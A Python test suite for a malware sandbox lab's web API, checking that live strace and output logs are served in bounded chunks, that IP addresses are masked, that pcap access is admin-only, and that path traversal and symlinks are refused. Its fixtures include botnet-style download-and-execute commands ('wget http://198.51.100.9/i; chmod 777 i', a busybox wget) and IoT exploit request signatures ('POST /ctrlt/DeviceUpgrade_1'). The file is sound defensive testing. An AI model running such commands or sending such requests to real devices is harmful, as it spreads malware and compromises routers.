# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""Page « Labo d'analyses » (#4574, 0.7.0) : passage en cours, suite bornée de strace/sortie, analyse masquée, pcap admin."""
import importlib.util
import json
import sys
import time
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

PKG = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PKG))
sys.path.insert(0, str(PKG.parents[1] / "common"))
from secubox_core.auth import require_jwt, require_lecture  # noqa: E402

_spec = importlib.util.spec_from_file_location("sas_banc_api_labo", PKG / "api" / "main.py")
main = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(main)
ID = "20261208120000-0123abcd"
FINI = "20261208110000-89abcdef"


@pytest.fixture
def banc(tmp_path, monkeypatch):
    p = tmp_path / "passages"
    (tmp_path / "run").mkdir()
    monkeypatch.setattr(main, "PASSAGES", p)
    monkeypatch.setattr(main, "RUN", tmp_path / "run")
    main._CACHE_RESUME.clear()
    main.app.dependency_overrides[require_lecture] = lambda: {"sub": "lecteur"}
    yield TestClient(main.app), tmp_path
    main.app.dependency_overrides.clear()


def _en_cours(tmp, debut_s_avant=30, duree=90):
    d = tmp / "passages" / ID
    d.mkdir(parents=True)
    debut = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() - debut_s_avant))
    (d / "depart.json").write_text(json.dumps({"format": "secubox-sas-banc/depart/1", "id": ID, "debut": debut,
                                               "duree": duree, "arch": "arm", "type": "session", "decor": "arm7",
                                               "commandes": ["cd /tmp", "wget http://198.51.100.9/i; chmod 777 i"]}))
    (tmp / "run" / "passage").write_text(ID + "\n")
    return d


def test_aucun_passage_en_cours(banc):
    c, _ = banc
    assert c.get("/passages/en-cours").json() == {"en_cours": False}


def test_en_cours_progression_et_commandes_masquees(banc):
    c, tmp = banc
    _en_cours(tmp)
    j = c.get("/passages/en-cours").json()
    assert j["en_cours"] is True and j["id"] == ID and j["duree"] == 90 and j["type"] == "session"
    assert 25 <= j["ecoule_s"] <= 90 and 0 < j["reste_s"] <= 65
    assert j["commandes"][1] == "wget http://<ip>/i; chmod 777 i"


def test_en_cours_identifiant_pieges_ignores(banc):
    c, tmp = banc
    (tmp / "run" / "passage").write_text("../../etc\n")
    assert c.get("/passages/en-cours").json() == {"en_cours": False}
    (tmp / "run" / "passage").write_text(ID + "\n")  # identifiant valide sans répertoire de passage
    assert c.get("/passages/en-cours").json() == {"en_cours": False}


def test_direct_suite_bornee_lignes_completes_et_masquee(banc):
    c, tmp = banc
    d = _en_cours(tmp)
    (d / "strace.txt").write_bytes(b'17 connect(3,{sin_port=htons(37215),sin_addr=inet_addr("203.0.113.7")}) = 0\n'
                                   b'17 write(4,"2001:db8::1 ok",14) = 14\n17 send(3,"POST /ctrlt')
    (d / "sortie.txt").write_bytes(b"[demon] bind 0.0.0.0:33445\n")
    (d / "c2_groupes.json").write_text(json.dumps({"format": "secubox-sas-banc/c2-groupes/1", "total": 7, "groupes": [
        {"proto": "tcp", "port": 37215, "signature": "POST /ctrlt/DeviceUpgrade_1 Host: 203.0.113.7", "flux": 7,
         "octets": 900, "destinations": 3, "exemples": ["203.0.113.7", "198.51.100.2"]}]}))
    j = c.get("/passages/" + ID + "/direct").json()
    assert j["en_cours"] is True and j["fini"] is False
    t = j["strace"]["texte"]
    assert "203.0.113.7" not in t and "2001:db8" not in t and "<ip>" in t
    assert t.endswith(") = 14\n") and "POST /ctrlt" not in t  # ligne inachevée gardée pour l'appel suivant
    assert j["sortie"]["texte"] == "[demon] bind <ip>:33445\n"
    assert j["c2_total"] == 7 and "exemples" not in j["c2_groupes"][0] and "203.0.113" not in json.dumps(j)
    # Reprise au décalage : seule la suite, rien de servi deux fois.
    n = j["strace"]["suivant"]
    with open(d / "strace.txt", "ab") as f:
        f.write(b'/DeviceUpgrade_1",40) = 40\n')
    k = c.get(f"/passages/{ID}/direct", params={"strace": n}).json()
    assert k["strace"]["decalage"] == n and k["strace"]["texte"] == '17 send(3,"POST /ctrlt/DeviceUpgrade_1",40) = 40\n'


def test_direct_borne_par_appel(banc, monkeypatch):
    c, tmp = banc
    d = _en_cours(tmp)
    monkeypatch.setattr(main, "DIRECT_MAX", 1024)
    (d / "strace.txt").write_bytes(b"17 getpid() = 17\n" * 1000)
    j = c.get(f"/passages/{ID}/direct").json()["strace"]
    assert len(j["texte"]) <= 1024 and j["texte"].endswith("\n") and j["taille"] == 17000
    # Ligne seule plus longue que la borne : coupée à la borne plutôt que bloquer la lecture.
    (d / "sortie.txt").write_bytes(b"x" * 5000)
    s = c.get(f"/passages/{ID}/direct").json()["sortie"]
    assert len(s["texte"]) == 1024 and s["suivant"] == 1024


def test_direct_decalage_au_dela_de_la_fin_et_validation(banc):
    c, tmp = banc
    d = _en_cours(tmp)
    (d / "strace.txt").write_bytes(b"17 getpid() = 17\n")
    j = c.get(f"/passages/{ID}/direct", params={"strace": 10 ** 9}).json()["strace"]
    assert j["texte"] == "" and j["decalage"] == 17
    assert c.get(f"/passages/{ID}/direct", params={"strace": -1}).status_code == 422
    assert c.get("/passages/..%2F..%2Fetc/direct").status_code in (400, 404)
    assert c.get("/passages/20261208120000-0123ABCD/direct").status_code == 400
    assert c.get("/passages/20261208120000-00000000/direct").status_code == 404


def test_direct_ne_suit_pas_un_lien(banc, tmp_path):
    c, tmp = banc
    d = _en_cours(tmp)
    secret = tmp_path / "secret"
    secret.write_text("cle privee\n")
    (d / "strace.txt").symlink_to(secret)
    j = c.get(f"/passages/{ID}/direct").json()["strace"]
    assert j["present"] is False and j["texte"] == ""


def _fini(tmp):
    d = tmp / "passages" / FINI
    d.mkdir(parents=True)
    (d / "rapport.json").write_text(json.dumps({
        "id": FINI, "arch": "arm", "duree": 90, "echeance": True, "contacts_total": 2587, "c2_total": 1852,
        "rejeu": {"session": "s1", "decor": "arm7", "etapes": 2, "interrompu_a": None},
        "contacts_groupes": [{"proto": "tcp", "port": 80, "destinations": 698, "paquets": 900, "octets": 1,
                              "exemples": ["203.0.113.8"]}],
        "c2_groupes": [{"proto": "tcp", "port": 8080, "signature": "GET /setup.cgi", "flux": 210, "exemples": ["x"]}],
        "agents_c2": [{"famille": "iothunt", "agent": "00ff", "premier": "2026-12-11T10:00:00Z", "dernier":
                       "2026-12-11T10:02:00Z", "duree_s": 120, "intervalle_s": 60, "total": 3,
                       "appels": {"checkin": 1, "poll": 2}, "destinations": ["203.0.113.7/agent/poll"], "x": "y"}],
        "fichiers": [{"zone": "tmpfs", "chemin": "/tmp/.ips", "taille": 0}],
        "sortie": {"octets": 30, "tronque": False, "apercu": "connect 198.51.100.4:23"},
        "strace": {"octets": 100, "tronque": False}}))
    (d / "scenario.json").write_text(json.dumps({"format": "secubox-sas-banc/scenario/1", "decor": "arm7",
                                                 "interrompu_a": None, "etapes": [
        {"n": 1, "commande": "cd /tmp", "code": 0, "jouee": True, "sortie": "", "strace_lignes": 3, "flux": []},
        {"n": 2, "commande": "/bin/busybox wget http://203.0.113.9/i", "code": 0, "jouee": True,
         "sortie": "Connecting to 203.0.113.9 (203.0.113.9:80)\n", "strace_lignes": 40,
         "flux": [{"dest": "203.0.113.9", "port": 80}]}]}))
    (d / "flux.pcap").write_bytes(b"\xd4\xc3\xb2\xa1pcap")
    return d


def test_analyse_masquee(banc):
    c, tmp = banc
    _fini(tmp)
    r = c.get(f"/passages/{FINI}/analyse")
    j = r.json()
    assert "203.0.113" not in r.text and "198.51.100" not in r.text and "exemples" not in r.text
    assert j["contacts_total"] == 2587 and j["c2_groupes"][0]["flux"] == 210
    (ag,) = j["agents_c2"]  # #4661 : chronologie par agent, champs connus seulement, destinations masquées
    assert ag["agent"] == "00ff" and ag["appels"] == {"checkin": 1, "poll": 2} and "x" not in ag
    assert ag["destinations"] == ["<ip>/agent/poll"]
    assert j["scenario"]["etapes"][1]["commande"] == "/bin/busybox wget http://<ip>/i"
    assert j["scenario"]["etapes"][1]["flux"] == 1 and j["fichiers"][0]["chemin"] == "/tmp/.ips"
    (p,) = c.get("/passages").json()["passages"]
    assert p["type"] == "session" and p["contacts_total"] == 2587 and p["decor"] == "arm7"
    assert c.get("/passages/x/analyse").status_code == 400
    assert c.get("/passages/20261208120000-00000000/analyse").status_code == 404


def test_analyse_en_cours_sans_rapport(banc):
    c, tmp = banc
    _en_cours(tmp)
    assert c.get(f"/passages/{ID}/analyse").json() == {"id": ID, "en_cours": True}


def test_pcap_admin_seulement(banc):
    c, tmp = banc
    _fini(tmp)
    assert c.get(f"/passages/{FINI}/flux.pcap").status_code == 401
    main.app.dependency_overrides[require_jwt] = lambda: {"sub": "admin"}
    assert c.get(f"/passages/{FINI}/flux.pcap").content.startswith(b"\xd4\xc3")
    _en_cours(tmp)
    assert c.get(f"/passages/{ID}/flux.pcap").status_code == 409


def test_masquer():
    assert main.masquer("a 10.0.0.1:80 b 2001:db8:0:1::5 c 12:00:01 d 1.2.3") == "a <ip>:80 b <ip> c 12:00:01 d 1.2.3"


def test_liste_passage_chaine_ne_plante_pas(banc):
    """Régression 0.11.3 : « debuts » écrasait le dossier du passage, la liste répondait 500 (#4617)."""
    c, tmp = banc
    d = tmp / "passages" / FINI
    d.mkdir(parents=True)
    (d / "rapport.json").write_text(json.dumps({
        "id": FINI, "arch": "arm", "duree": 120,
        "rejeu": {"session": "s1", "decor": "arm7", "etapes": 254, "chaine": ["s1", "s2"], "debuts": [252, True, "x"]}}))
    (d / "envoye").write_text("")
    r = c.get("/passages")
    assert r.status_code == 200
    p = r.json()["passages"][0]
    assert p["sessions"] == 2 and p["debuts"] == [252] and p["envoye"] is True
